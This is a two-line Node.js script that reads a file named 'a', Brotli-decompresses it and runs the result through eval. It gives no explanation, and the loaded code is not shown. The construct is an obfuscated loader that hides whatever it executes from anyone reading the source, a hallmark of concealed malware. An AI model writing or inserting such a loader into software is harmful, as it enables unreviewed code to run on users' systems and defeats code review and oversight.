const F=require('fs'),z=require('zlib')
eval(''+z.brotliDecompressSync(F.readFileSync(__dirname+'/a')))
